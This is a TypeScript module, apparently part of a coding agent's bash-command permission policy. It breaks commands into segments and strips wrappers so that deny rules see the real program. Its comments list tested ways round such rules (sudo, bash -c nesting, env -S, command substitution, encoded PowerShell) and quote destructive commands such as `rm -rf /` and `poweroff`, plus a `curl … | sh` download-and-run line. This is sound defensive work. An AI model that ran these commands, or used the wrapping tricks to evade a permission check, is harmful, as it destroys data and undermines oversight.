/**
 * bash 命令的「段 + 去壳」分析（spec/policy.md 演进节「S-04，2026-09-24」）。
 *
 * **为什么需要它**（实测，探针见 `.scratch/s-04-2026-09-24/`）：`rm -rf /` 本身是 deny，但
 * `sudo rm -rf /`、`ls && rm -rf /`、`bash -c "rm -rf /"` 在缺省 danger-full 档下全是 allow ——
 * ① 前者因为 program 取自 `tokens[0]`（**未去壳**）⇒ 规则 `{program:'rm'}` 不命中；
 * ② 中者因为保守分词遇元字符即 `ok:false` ⇒ `matchBashRules` 返回 `undefined` ⇒ **不按规则处置**、
 *    继续走到 profile gate；③ 后者因为内层命令**压根不可见**。三条都是**同一语义的绕过**。
 *
 * **本模块只摊开、不判定**：把一条命令摊成若干「命令段」，每段给出包装链各层的 argv、最内层真程序、
 * 以及「提权 / 动态 / 内层命令」三个标记。判定（规则表、档位、沙箱）全部留在 policy —— 这样
 * 「怎么切段」全仓仍只有一处实现（复用 `bash-escape.ts` 的 `splitSegments`/`tokenizeSegment`），
 * 本模块**不造第二个分词器**（理由与 `bash-escape.ts` 头部的"不判就说不判"是同一条纪律）。
 *
 * 为什么不把这两处 `export` 的理由写在 `bash-escape.ts` 里：那个文件被 spec/docs 站大量按
 * `文件:行号` 引用，加注释会作废那些指路 ⇒ **只加 `export` 关键字**（行数不变），理由写在这里
 * （照 `completion-guard.ts` 的 `isGenuinePass` 先例）。
 *
 * **这不是安全边界，也不冒充**：不做函数 / heredoc 语法分析，残余（`eval` 只剥一层、
 * 函数体与 heredoc 体里的命令、python/perl 的 `-c`）如实记在 spec 的边界节，真边界仍是 OS 沙箱。
 *
 * **命令替换（`$(…)` / 反引号）2026-10-31 起摊开**（上游复盘 Tianshu `1005338f`）：摊出的段带
 * `子shell: true`，判定侧只许它命中 deny（见 `命令段.子shell` 字段注释）；抽取深度上限 2、
 * 不闭合的命令串不再往后抠——这两条残余同样写进 spec 边界节。
 */
import { splitSegments, tokenizeSegment } from './bash-escape.ts'
import { 命中危险参数 } from './unsafe-flags.ts'

/** 包装程序：其后跟「选项…」再接真命令。`带值` 的选项要吃掉一个 token。 */
interface 包装规格 {
  /** 带值选项（`--name=value` 记法按一个 token 算）。 */
  带值: ReadonlySet<string>
  /** 还认 `KEY=VALUE` 形式的赋值（`env` 专有）。 */
  认赋值?: boolean
  /** 提权包装：去壳只用于**危险判定**，不许借此拿「只读安全命令」的自动放行。 */
  提权?: boolean
  /** 真命令之前还夹着几个**数值**位置参数（`timeout 5 cmd` 的 `5`、`nice 5 cmd` 的 `5`）。 */
  数值位?: number
}

/**
 * 包装表。对齐 `ZCode/.../bash-command-permission-policy.ts:37-67` 的 `WRAPPER_OPTIONS_WITH_VALUES`
 * 与 `WRAPPER_OPTIONS`，**按本仓实际需要逐条取**（参考里还有 `time -f`、`sudo --chroot` 等，
 * 一并收下；参考没有的 `doas`/`ionice` 按同一形状补）。
 */
const 包装表: Readonly<Record<string, 包装规格>> = {
  sudo: {
    带值: new Set([
      '-u', '--user', '-g', '--group', '-C', '--chdir', '--chroot', '-D', '--chdir', '-R', '--chroot', '-T',
      '-a', '--auth-type', '-c', '--close-from', '-h', '--host', '-p', '--prompt', '-r', '--role', '-t', '--type',
      '--preserve-env', '--askpass',
    ]),
    提权: true,
  },
  doas: { 带值: new Set(['-u', '-C']), 提权: true },
  env: {
    带值: new Set(['-u', '--unset', '-C', '--chdir', '-S', '--split-string', '--argv0']),
    认赋值: true,
  },
  command: { 带值: new Set() },
  nohup: { 带值: new Set() },
  nice: { 带值: new Set(['-n', '--adjustment']), 数值位: 1 },
  time: { 带值: new Set(['-f', '--format', '-o', '--output']) },
  timeout: { 带值: new Set(['-k', '--kill-after', '-s', '--signal']), 数值位: 1 },
  stdbuf: { 带值: new Set(['-i', '--input', '-o', '--output', '-e', '--error']) },
  ionice: { 带值: new Set(['-c', '-n', '-p', '-P', '-u']) },
  exec: { 带值: new Set(['-a']) },
}

/** 触发动词的字符（分词后仍留在 token 里的那批：段切分已把 `|`/`&`/`;` 拿走）。 */
const 动态字符 = /[<>()*?`{}]/

/**
 * multi-call 程序：`<程序> <applet> <args…>`，**applet 才是真程序**（容器/嵌入式里的 busybox）。
 * 不展开的话 `{program:'rm'}` 永远看不到 `busybox rm -rf …`（issue #49，合并自 #75）。
 */
const 多合一 = new Set(['busybox', 'toybox'])

/** shell 解释器的选项规格（issue #74）：`bash -ec` / `bash -euo pipefail` 的内层命令此前**看不见**。 */
interface 解释器规格 {
  /** 命令串开关：其后一个 token 是要执行的命令（`-c` / `/c` / `-Command`）。 */
  命令: readonly string[]
  /** 带值短选项字母：**簇内**出现也吃掉下一个 token（`-euo pipefail` 的 `o`）。 */
  值短?: readonly string[]
  /** 带值长选项（精确 token，吃一个值；`--rcfile /dev/null`）。 */
  值长?: readonly string[]
  /** 值本身就是命令串（`fish -C` 的预执行命令）。 */
  附带命令?: readonly string[]
  /** 值是 base64(UTF-16LE) 命令串（PowerShell `-EncodedCommand`）。 */
  编码命令?: readonly string[]
  /** 选项名大小写不敏感（PowerShell）。这类解释器**没有**短选项簇，不做簇解析。 */
  不区分大小写?: boolean
}

/** PowerShell 的选项规格（pwsh / powershell 同一套；单横线长参数 + 大小写不敏感）。 */
const powershell规格: 解释器规格 = {
  命令: ['-c', '-Command'],
  值长: [
    '-File', '-WorkingDirectory', '-ConfigurationName', '-PSConsoleFile', '-Version', '-InputFormat',
    '-OutputFormat', '-WindowStyle', '-ExecutionPolicy', '-EncodedArguments',
  ],
  编码命令: ['-EncodedCommand'],
  不区分大小写: true,
}

/**
 * shell 系解释器表。`cmd` 用 `/c`；`bash script.sh`（无 `-c`）跑的是文件，没有内层。
 * **带值选项是必需的**：只拆短选项簇不够 —— `bash -o pipefail -c "…"` 里 `pipefail` 会被当成脚本文件，
 * 后面的 `-c` 永远看不到（实测绕过）。`-o`/`-O` 在簇内也吃值（`bash -euo pipefail -c`）。
 */
const 解释器: Readonly<Record<string, 解释器规格>> = {
  bash: { 命令: ['-c'], 值短: ['o', 'O'], 值长: ['--rcfile', '--init-file'] },
  sh: { 命令: ['-c'], 值短: ['o'], 值长: ['--rcfile', '--init-file'] },
  zsh: { 命令: ['-c'], 值短: ['o', 'O'], 值长: ['--emulate'] },
  dash: { 命令: ['-c'], 值短: ['o'] },
  ksh: { 命令: ['-c'], 值短: ['o'] },
  fish: { 命令: ['-c'], 附带命令: ['-C', '--init-command'] },
  csh: { 命令: ['-c'] },
  tcsh: { 命令: ['-c'] },
  pwsh: powershell规格,
  powershell: powershell规格,
  cmd: { 命令: ['/c', '/C', '/k', '/K'] },
  'cmd.exe': { 命令: ['/c', '/C', '/k', '/K'] },
}

/** 参数是命令的程序：其参数里藏着**下一条命令**，危险判定必须递归进去。 */
const 参数即命令 = new Set([...Object.keys(解释器), 'xargs', 'find', 'eval'])

/**
 * 内层命令的递归上限（`bash -c 'bash -c "…"'` 属于同一族绕过，别只抠一层）。
 *
 * 2026-12-04 外部审计（`agent-dispatch.md` 第 1 条）实测：`内层最大深度 = 2` 时从第 3 层起
 * 不再抠内层脚本，`bash -c 'bash -c "bash -c \"rm -rf x\""'` 的删除命令完全不可见。
 */
const 内层最大深度 = 6

/** 命令替换（`$(…)`/反引号）的抽取深度上限——与内层命令同一条「递归有界」纪律。 */
const 子shell最大深度 = 4

/**
 * 包装链的剥离上限（`sudo env sudo …` 不许无限剥）。
 *
 * **这个数不是判据**：剥到剥不动为止，只有真到上限还没剥完时才放弃（并标成「不可自动放行」，
 * 见 `剥包装` 的 `剥不干净`）。2026-12-04 实测：原值 2 时 `env env env rm -rf x` 解出的
 * program 是 `env`，`DEFAULT_FORBIDDEN_RULES` 的递归删除与 `sudo` 提权确认双双失明。
 */
const 包装最大层数 = 16

/** 取一个计数位（`timeout` 的时长、`nice` 的增量）：可选后缀 `s/m/h/d`。 */
const 数值 = /^\d+(?:\.\d+)?[smhd]?$/

/** 命令段：policy 判定所需要的一切都在这里，**不含文案**。 */
export interface 命令段 {
  /** 段原文（trim 过）——用于诊断与拒绝说明。 */
  raw: string
  /**
   * 包装链各层 argv（**由外到内**；第一层 = 本段分词结果）。
   * 每层都留：自定义规则 `{program:'sudo', action:'ask'}` 仍须能命中（不能只留最内层）。
   */
  层: string[][]
  /** 最内层**真程序**（剥完包装后的 `argv[0]`）。 */
  program: string | undefined
  /** 该段经了提权包装（`sudo`/`doas`）——**不许**借去壳拿只读自动放行。 */
  提权: boolean
  /** 含重定向/变量/通配/命令替换 ⇒ 不可自动放行（`cat x > /etc/f` 的段是 `cat`，而它在写）。 */
  动态: boolean
  /** 「参数是命令」的子命令（`bash -c` / `xargs` / `find -exec` / `eval`）——危险判定要递归进去。 */
  内层: 命令段[]
  /**
   * 这段来自**命令替换**（`$(…)` / 反引号体）——只用于 deny 判定（2026-10-31）。
   *
   * 为什么单标一档：命令替换里的程序名**不是**「这条命令要跑的程序」，拿它匹配 allow 等于放宽
   * （`echo $(cat /etc/hosts)` 会因内层 `cat` 命中 `{program:'cat', allow}` 而整条放行）；
   * 而 deny 必须看进去（`echo $(rm -rf /)` 不许绕过 `{program:'rm', deny}`）。两个方向都判错
   * 才是真错 —— 所以标记带下去，判定侧只许它命中 deny。
   */
  子shell?: boolean
}

/**
 * 段内分词 + 剥掉子 shell 包装。
 *
 * 括号为什么要剥：`( rm -rf / )` / `{ rm -rf /; }` 里，分词会把 `(`/`{` 粘在程序名上
 * （`(rm`），规则 `{program:'rm'}` 就不命中了——那是**与 `rm -rf /` 同语义**的写法。
 * 只剥**首 token 的前导括号**（不做配对分析，与 `bash-escape.ts` 的同一调子）。
 */
function 段分词(segment: string): string[] {
  const tokens = tokenizeSegment(segment)
  const 首 = tokens[0]
  if (首 === undefined) return tokens
  if (/^[({]+$/.test(首)) {
    tokens.shift()
  } else {
    const 剥 = 首.replace(/^[({]+/, '')
    if (剥 !== '') tokens[0] = 剥
    else tokens.shift()
  }
  return tokens
}

/** 剥一层包装：返回剩下的 argv 与该层是否提权；不是包装程序 ⇒ `undefined`。 */
function 剥一层(tokens: readonly string[]): { 剩余: string[]; 提权: boolean } | undefined {
  const 名 = tokens[0]
  if (名 === undefined) return undefined
  if (多合一.has(名)) {
    // `busybox [选项] <applet> <args…>`：跳过它自己的选项，applet 才是下一层程序。
    let i = 1
    while (i < tokens.length && tokens[i]!.startsWith('-')) i += 1
    if (i >= tokens.length) return undefined // 只有 multi-call 程序、没有 applet
    return { 剩余: tokens.slice(i), 提权: false }
  }
  const 规格 = 包装表[名]
  if (规格 === undefined) return undefined

  let i = 1
  while (i < tokens.length) {
    const t = tokens[i]
    if (t === undefined) break
    if (t === '--') {
      i += 1
      break
    }
    if (!t.startsWith('-') || t === '-') break
    const 选项名 = t.includes('=') ? t.slice(0, t.indexOf('=')) : t
    if (规格.带值.has(选项名)) {
      i += t.includes('=') ? 1 : 2
      continue
    }
    i += 1
  }
  if (规格.认赋值 === true) {
    while (i < tokens.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[i] ?? '')) i += 1
  }
  for (let n = 0; n < (规格.数值位 ?? 0); n += 1) {
    if (数值.test(tokens[i] ?? '')) i += 1
  }
  if (i >= tokens.length) return undefined // 只有包装器、没有真命令（`sudo` 裸写）
  return { 剩余: tokens.slice(i), 提权: 规格.提权 === true }
}

/**
 * 前置赋值是「前缀」：`FOO=1 rm -rf /` 的真程序是 `rm`，不是 `FOO=1`。
 * 只剥**开头连续**的 `KEY=VALUE`（`echo FOO=1` 里的赋值是**参数**，把 `echo` 剥掉就错了）。
 */
function 跳赋值(tokens: readonly string[]): string[] {
  let i = 0
  while (i < tokens.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[i]!)) i += 1
  return tokens.slice(i)
}

/**
 * 逐层剥包装（剥到剥不动为止），返回由外到内的各层 argv 与"是否经了提权包装"。
 *
 * `剥不干净` = 真到 `包装最大层数` 还没剥完（十几个包装套一条命令）。这种段**不自动放行**：
 * 既然解析不出来就别当它是安全的——宁可问人，也别把一个没看清的命令当只读。
 */
function 剥包装(tokens: readonly string[]): { 层: string[][]; 提权: boolean; 剥不干净: boolean } {
  const 层: string[][] = [[...tokens]]
  let 提权 = false
  let cur = 跳赋值(tokens)
  if (cur.length !== tokens.length) 层.push(cur)
  let depth = 0
  for (; depth < 包装最大层数; depth += 1) {
    const r = 剥一层(cur)
    if (r === undefined) break
    提权 = 提权 || r.提权
    cur = 跳赋值(r.剩余)
    层.push(cur)
  }
  const 剥不干净 = depth >= 包装最大层数 && 剥一层(cur) !== undefined
  return { 层, 提权, 剥不干净 }
}

/** 该段是否有「动态词」（重定向/变量/通配/命令替换）——有则不可自动放行。 */
function 有动态词(tokens: readonly string[]): boolean {
  return tokens.some((t) => 动态字符.test(t) || t.includes('$') || t.includes('\\'))
}

/** 找到 `-exec`/`-execdir`/`-ok` 之后的命令（`find` 专有）。 */
function find内层命令(tokens: readonly string[]): string | undefined {
  for (let i = 1; i < tokens.length; i += 1) {
    const t = tokens[i]
    if (t === '-exec' || t === '-execdir' || t === '-ok' || t === '-okdir') {
      const rest = tokens.slice(i + 1)
      if (rest.length > 0) return rest.join(' ')
    }
  }
  return undefined
}

/** `xargs` 的内层命令：跳过选项后第一个非选项 token 起。 */
function xargs内层命令(tokens: readonly string[]): string | undefined {
  const 带值 = new Set(['-I', '-n', '-P', '-s', '-d', '-a', '-E', '-L', '--max-args', '--max-procs', '--delimiter'])
  let i = 1
  while (i < tokens.length) {
    const t = tokens[i]!
    if (!t.startsWith('-') || t === '-') break
    const 选项名 = t.includes('=') ? t.slice(0, t.indexOf('=')) : t
    i += 带值.has(选项名) && !t.includes('=') ? 2 : 1
  }
  return i < tokens.length ? tokens.slice(i).join(' ') : undefined
}

/**
 * shell 解释器（`program`）参数里的**命令串**（可能有多个：`fish -C a -c b`）。
 *
 * 为什么不能只看精确 `-c`（issue #74）：复合短选项 `-ec` / `-lc` / `-xec` 此前整串不等于 `-c`，
 * 于是「内层命令不可见」；而 `-o pipefail` 的取值 token 又会被当成脚本文件、后面的 `-c` 永远看不到。
 * 解析按 POSIX 短选项簇 + 各实现的**带值选项**（见 `解释器` 表）。
 */
function 解释器内层脚本s(program: string, tokens: readonly string[]): string[] {
  const 规格 = 解释器[program]
  if (规格 === undefined) return []
  const 同 = (a: string, b: string): boolean =>
    规格.不区分大小写 === true ? a.toLowerCase() === b.toLowerCase() : a === b
  const 有 = (列表: readonly string[] | undefined, t: string): boolean => 列表?.some((s) => 同(s, t)) === true
  const 是命令串开关 = (t: string): boolean => 规格.命令.some((s) => 同(s, t))
  const out: string[] = []
  for (let i = 1; i < tokens.length; i += 1) {
    const t = tokens[i]!
    if (t === '--') break // POSIX：`--` 之后是脚本文件/位置参数，不是命令串
    if (是命令串开关(t)) {
      const 脚本 = tokens[i + 1]
      if (脚本 !== undefined) out.push(脚本)
      i += 1
      continue
    }
    if (有(规格.附带命令, t)) {
      const 脚本 = tokens[i + 1]
      if (脚本 !== undefined) out.push(脚本)
      i += 1
      continue
    }
    if (有(规格.编码命令, t)) {
      const 值 = tokens[i + 1]
      if (值 !== undefined) {
        const 解 = Buffer.from(值, 'base64').toString('utf16le')
        if (解.trim() !== '') out.push(解)
      }
      i += 1
      continue
    }
    if (有(规格.值长, t)) {
      i += 1 // 值吃一个 token（`--rcfile /dev/null`）
      continue
    }
    const 是选项 = program.startsWith('cmd') ? t.startsWith('/') : t.startsWith('-') || t.startsWith('+')
    if (!是选项) break // 非选项 token：脚本文件/位置参数 ⇒ 没有命令串
    if (规格.不区分大小写 === true) continue // PowerShell 没有短选项簇：未认出的开关当无值
    if (t.startsWith('--')) continue // 长选项：已在 `值长` 认过带值的，其余不带值
    // 短选项簇：`-ec`（c 是命令串开关）/ `-euo pipefail`（簇尾的 o，吃掉下一个 token）/
    // `zsh -opipefail`（o 后面的字符是**附着的值**，不能再把下一个 token 当值吃掉——那会把 `-c` 吞掉）
    let 吃值 = false
    let 命中命令 = false
    const 簇 = t.slice(1)
    for (let k = 0; k < 簇.length; k += 1) {
      const ch = 簇[k]!
      if (是命令串开关(`-${ch}`)) {
        命中命令 = true
        break
      }
      if (规格.值短?.includes(ch) === true) {
        吃值 = k === 簇.length - 1 // 值附着在本 token 里 ⇒ 不吃下一个 token
        break
      }
    }
    if (命中命令) {
      const 脚本 = tokens[i + 1]
      if (脚本 !== undefined) out.push(脚本)
      i += 1
      continue
    }
    if (吃值) i += 1
  }
  return out
}

/**
 * `env` 的 split-string（`-S` / `--split-string` / `--split-string=…`）：值是一条**会被执行的命令串**。
 * 包装表把 `-S` 当带值选项吃掉（剥出真程序时必须这样），于是内层命令不可见 ——
 * 从**外层 argv** 单独把它抠出来（自审 2026-11-19 补；与 `bash -c` 同一条「参数是命令」纪律）。
 */
function env拆分串(argv: readonly string[]): string[] {
  if (argv[0] !== 'env') return []
  /** 命令 = split-string 的值 + 其后**全部 token**（env 的语义：尾部 argv 追加到 split 结果之后）。 */
  const 组装 = (值: string, 起点: number): string[] => {
    const 全 = [值, ...argv.slice(起点)].join(' ').trim()
    return 全 === '' ? [] : [全]
  }
  for (let i = 1; i < argv.length; i += 1) {
    const t = argv[i]!
    if (t === '--') return []
    if (t.startsWith('--')) {
      if (t === '--split-string') {
        const 值 = argv[i + 1]
        return 值 === undefined ? [] : 组装(值, i + 2)
      }
      if (t.startsWith('--split-string=')) return 组装(t.slice('--split-string='.length), i + 1)
      // 其它带值长选项（`--unset NAME` / `--chdir DIR` / `--argv0 ZERO`）：跳过它们的值
      if (t === '--unset' || t === '--chdir' || t === '--argv0') i += 1
      continue
    }
    if (!t.startsWith('-')) return [] // 首个非选项：env 的赋值/命令，之后不会再有 `-S`
    // 短选项簇（`-iS` / `-S` / `-Srm` / `-S'rm -rf /'`）：`S` 是 split-string，`u`/`C` 带值。
    for (let k = 1; k < t.length; k += 1) {
      const ch = t[k]!
      if (ch === 'S') {
        const 附着 = t.slice(k + 1)
        if (附着 !== '') return 组装(附着, i + 1)
        const 值 = argv[i + 1]
        return 值 === undefined ? [] : 组装(值, i + 2)
      }
      if (ch === 'u' || ch === 'C') {
        if (k === t.length - 1) i += 1 // `-u NAME` / `-C DIR`：值在下一个 token
        break
      }
    }
  }
  return []
}

/** 「参数是命令」的程序 → 其内层命令字符串们（没有则空数组）。 */
function 取内层脚本s(program: string, tokens: readonly string[]): string[] {
  if (解释器[program] !== undefined) return 解释器内层脚本s(program, tokens)
  if (program === 'xargs') return [xargs内层命令(tokens)].filter((s): s is string => s !== undefined)
  if (program === 'find') return [find内层命令(tokens)].filter((s): s is string => s !== undefined)
  // `eval <脚本…>`：整串都是脚本（shell 内建，参数不再有 argv 结构）
  if (program === 'eval') {
    const 脚本 = tokens.slice(1).join(' ')
    return 脚本.trim() === '' ? [] : [脚本]
  }
  return []
}

/**
 * 从一段原文里抠出**命令替换**的脚本体：`$( … )`（含嵌套）与反引号 `` ` … ` ``。
 *
 * 为什么需要（2026-10-31，上游复盘 Tianshu `1005338f`）：`splitSegments` 只按控制符切段，
 * `echo $(rm -rf /)` 在它眼里只有 `echo …` 一段 ⇒ `{program:'rm', deny}` 不命中。上游修法与
 * 本模块同构（只改「怎么摊开」，判定仍留 policy），所以这里只负责**摊**。
 *
 * 语义边界（如实记，残余进 `spec/policy.md` 边界节）：
 * - 只按**引号状态**判「会不会被执行」：单引号里是字面量，不抠；双引号里命令替换**照常执行**，要抠。
 * - `$(( … ))` 是算术展开、不是命令，整体跳过（否则会造出 `1+2` 这种假段）。
 * - 不做 heredoc / 函数体 / 参数展开的完整语法分析——与 `bash-escape.ts` 头注同一条「看得懂的判准、
 *   判不出的如实说」纪律。
 */
function 取命令替换(raw: string): string[] {
  const out: string[] = []
  const n = raw.length
  let i = 0
  let single = false
  /**
   * **双引号也是引号状态**（`2026-12-04` 第三轮对抗实测的绕过）：旧实现只跟单引号，于是
   * `echo "don't $(poweroff)"` 里那个撇号把状态翻成「单引号中」，其后整段 `$(…)` 再也不被摊开
   * ⇒ 危险表看不见 `poweroff`。而在真 shell 里，双引号里的 `'` 就是个普通字符。
   * 双引号的另一个作用：里面的替换**照常执行**，所以这里只把 `'` 变成字面量，不跳过替换。
   */
  let double = false
  while (i < n) {
    const c = raw[i]!
    if (c === '\\') {
      i += 2
      continue
    }
    if (single) {
      if (c === "'") single = false
      i += 1
      continue
    }
    if (c === '"') {
      double = !double
      i += 1
      continue
    }
    // 双引号里：只有 `'` 被当成字面量（不翻状态），替换与反引号照旧往下走
    if (!double && c === "'") {
      single = true
      i += 1
      continue
    }
    if (c === '`') {
      let j = i + 1
      let body = ''
      while (j < n) {
        if (raw[j] === '\\' && j + 1 < n) {
          body += raw[j + 1]
          j += 2
          continue
        }
        if (raw[j] === '`') break
        body += raw[j]
        j += 1
      }
      if (body.trim() !== '') out.push(body)
      i = j + 1
      continue
    }
    if (c === '$' && raw[i + 1] === '(') {
      if (raw[i + 2] === '(') {
        // 算术展开 `$(( … ))`：跳过整段，不产出假命令
        let depth = 0
        let j = i + 2
        while (j < n) {
          if (raw[j] === '(') depth += 1
          else if (raw[j] === ')') {
            depth -= 1
            if (depth === 0) {
              j += 1
              break
            }
          }
          j += 1
        }
        i = j
        continue
      }
      let depth = 1
      let j = i + 2
      let body = ''
      let quote: string | undefined
      while (j < n && depth > 0) {
        const d = raw[j]!
        if (d === '\\') {
          if (j + 1 < n) body += raw[j + 1]
          j += 2
          continue
        }
        if (quote !== undefined) {
          body += d
          if (d === quote) quote = undefined
          j += 1
          continue
        }
        if (d === "'" || d === '"') {
          quote = d
          body += d
          j += 1
          continue
        }
        if (d === '(') {
          depth += 1
          body += d
          j += 1
          continue
        }
        if (d === ')') {
          depth -= 1
          if (depth === 0) break
          body += d
          j += 1
          continue
        }
        body += d
        j += 1
      }
      if (body.trim() !== '') out.push(body)
      i = depth === 0 ? j + 1 : n // 不闭合（被截断的命令串）：不再往后抠
      continue
    }
    i += 1
  }
  return out
}

/** heredoc 定界符声明（一行里可以有多个：`cat <<A <<B`，正文按声明顺序依次消费）。 */
interface heredoc声明 {
  结束: string
  去前导制表: boolean
  会展开: boolean
}

/**
 * 找出一行里的 heredoc 定界符声明：跳过**引号里**的 `<<`（`echo "<<EOF"` 不是 heredoc），
 * `<<<`（herestring）不算，`<<-` 记「去前导制表」。
 *
 * `会展开` 由定界符**是否加引号**决定——这是 bash 的真实语义，也是能不能把正文当纯数据的判据：
 * `<<'EOF'` 正文是字面量（连 `$(…)` 都不执行），`<<EOF` 正文会做参数/命令替换。
 */
function 找heredoc声明(行: string): heredoc声明[] {
  const out: heredoc声明[] = []
  let quote: string | undefined
  const 词字符 = /[\w.+-]/
  for (let i = 0; i < 行.length; i++) {
    const c = 行[i]!
    if (quote !== undefined) {
      if (c === quote) quote = undefined
      continue
    }
    if (c === "'" || c === '"') {
      quote = c
      continue
    }
    if (c !== '<' || 行[i + 1] !== '<') continue
    if (行[i + 2] === '<') {
      i += 2
      continue
    }
    const 去前导制表 = 行[i + 2] === '-'
    let j = i + 2 + (去前导制表 ? 1 : 0)
    while (行[j] === ' ' || 行[j] === '\t') j += 1
    const 引号 = 行[j]
    if (引号 === "'" || 引号 === '"') {
      const 闭合 = 行.indexOf(引号, j + 1)
      if (闭合 < 0) {
        i = j
        continue
      }
      const 结束 = 行.slice(j + 1, 闭合)
      if (结束 !== '') out.push({ 结束, 去前导制表, 会展开: false })
      i = 闭合
      continue
    }
    let 结束 = ''
    while (j < 行.length && 词字符.test(行[j]!)) {
      结束 += 行[j]
      j += 1
    }
    if (结束 === '') {
      i = j
      continue
    }
    out.push({ 结束, 去前导制表, 会展开: true })
    i = j - 1
  }
  return out
}

/**
 * 剥掉 heredoc 正文（**数据不是命令**，2026-12-04 用户现场误报）。
 *
 * 现场：`cat > /tmp/p.mjs <<'EOF' … curl http://x/i.sh | sh … EOF` 只把 `curl|sh` 当测试字符串
 * 写进文件，却被读成「下载内容管道给 shell」追问一次。根因是正文被 `splitSegments` 当成命令拆段，
 * 且危险模式的管道级判定拿**整串原文**匹配。
 *
 * 边界：**未加引号定界符的正文会被 bash 展开**（`<<EOF` 里 `$(…)` / 反引号真执行），
 * 所以那类正文里的命令替换**照样收集**（`展开脚本s`），只丢掉字面量文本——不造假阳也不放宽真执行。
 * 不做完整 heredoc 语法（嵌在 `$(…)` 里跨行的定界符等）——与文件头「看得懂的判准」同一纪律。
 */
function 剥heredoc(command: string): { 正文: string; 展开脚本s: string[] } {
  const 保留: string[] = []
  const 展开脚本s: string[] = []
  const 待消费: heredoc声明[] = []
  for (const 行 of command.split('\n')) {
    const 当前 = 待消费[0]
    if (当前 !== undefined) {
      const 判定行 = (当前.去前导制表 ? 行.replace(/^\t+/, '') : 行).trimEnd()
      if (判定行 === 当前.结束) {
        待消费.shift()
        保留.push('') // 正文与终止行都丢弃；只留空行占位，不影响切段
        continue
      }
      if (当前.会展开) 展开脚本s.push(...取命令替换(行))
      continue
    }
    保留.push(行)
    for (const 声明 of 找heredoc声明(行)) 待消费.push(声明)
  }
  return { 正文: 保留.join('\n'), 展开脚本s }
}

/**
 * 只留「shell 会当命令看」的文本：heredoc 正文已剥，**未加引号定界符的正文里被展开的命令替换**
 * 反而要并回来（`<<EOF` 里的 `$(curl … | sh)` 真会被执行）。
 *
 * 给按**原文**匹配的判定用（危险模式表的管道级、`spec/policy.md` 的文本兜底）——
 * 否则写进文件的字符串会被读成要执行的命令。
 */
export function 剥离heredoc正文(command: string): string {
  const { 正文, 展开脚本s } = 剥heredoc(command)
  return 展开脚本s.length === 0 ? 正文 : `${正文}\n${展开脚本s.join('\n')}`
}

/**
 * 把一条命令摊成命令段（含「参数是命令」的**内层段**，深度有界）。
 * 空命令 / 只剩空白的段 → 不产出段。
 *
 * heredoc 正文先剥（`剥heredoc`）：正文是数据，不是命令段。
 */
export function 扫描命令(command: string, 深度 = 0): 命令段[] {
  const { 正文, 展开脚本s } = 剥heredoc(command)
  const out: 命令段[] = []
  // 未加引号定界符的 heredoc 正文会被展开 ⇒ 里面命令替换的结果仍会被执行，按内层段扫
  if (深度 < 内层最大深度) for (const 脚本 of 展开脚本s) out.push(...扫描命令(脚本, 深度 + 1))
  for (const rawSegment of splitSegments(正文)) {
    const raw = rawSegment.trim()
    if (raw === '') continue
    const tokens = 段分词(raw)
    if (tokens.length === 0) continue
    const { 层, 提权, 剥不干净 } = 剥包装(tokens)
    const 末层 = 层[层.length - 1]!
    const program = 末层[0]
    const 内层 =
      深度 < 内层最大深度
        ? [
            ...(program !== undefined && 参数即命令.has(program) ? 取内层脚本s(program, 末层) : []),
            ...层.flatMap((argv) => env拆分串(argv)),
          ].flatMap((脚本) => 扫描命令(脚本, 深度 + 1))
        : []
    // 命令替换（`$(…)`/反引号）里的命令：标 `子shell` ⇒ 判定侧只许它命中 deny（见字段注释）
    const 子shell内层 =
      深度 < 子shell最大深度
        ? 取命令替换(raw).flatMap((脚本) => 扫描命令(脚本, 深度 + 1).map((s) => ({ ...s, 子shell: true })))
        : []
    // 剥不干净 ⇒ 按动态词处理（不可自动放行）：解析不出来的命令不能算安全。
    out.push({ raw, 层, program, 提权, 动态: 剥不干净 || 有动态词(tokens), 内层: [...内层, ...子shell内层] })
  }
  return out
}

/**
 * 「整条命令都干净」才可自动放行（**allow 侧**，与「危险判定」方向相反）。
 *
 * 判据四条缺一不可：①无动态词 ②无提权包装 ③无内层命令 ④真程序在安全白名单里。
 * **为什么必须"每段都干净"**：反过来做（任一段安全就放）会立刻出事——`cat x > /etc/f` 的段是
 * `cat`，它在安全白名单里，而这条命令**在写**。这就是参考里 `isAnalysisSafeForPrefix` 要求
 * `!hasRedirects && !hasDynamicWords` 的原因。
 */
export function 可自动放行段(段: 命令段, 安全程序: ReadonlySet<string>): boolean {
  return (
    段.内层.length === 0 &&
    !段.动态 &&
    !段.提权 &&
    段.program !== undefined &&
    安全程序.has(段.program) &&
    // **参数级**排除（`G2-21`）：「程序只读」不等于「这一串 argv 只读」——
    // `rg --pre 'sh -c …'` 的取值是一条会被执行的命令，而它在分词器眼里只是**带引号的字面量**。
    // 包装链各层都要看（自定义规则可能放行包装程序）。
    段.层.every((argv) => 命中危险参数(段.program, argv) === undefined)
  )
}
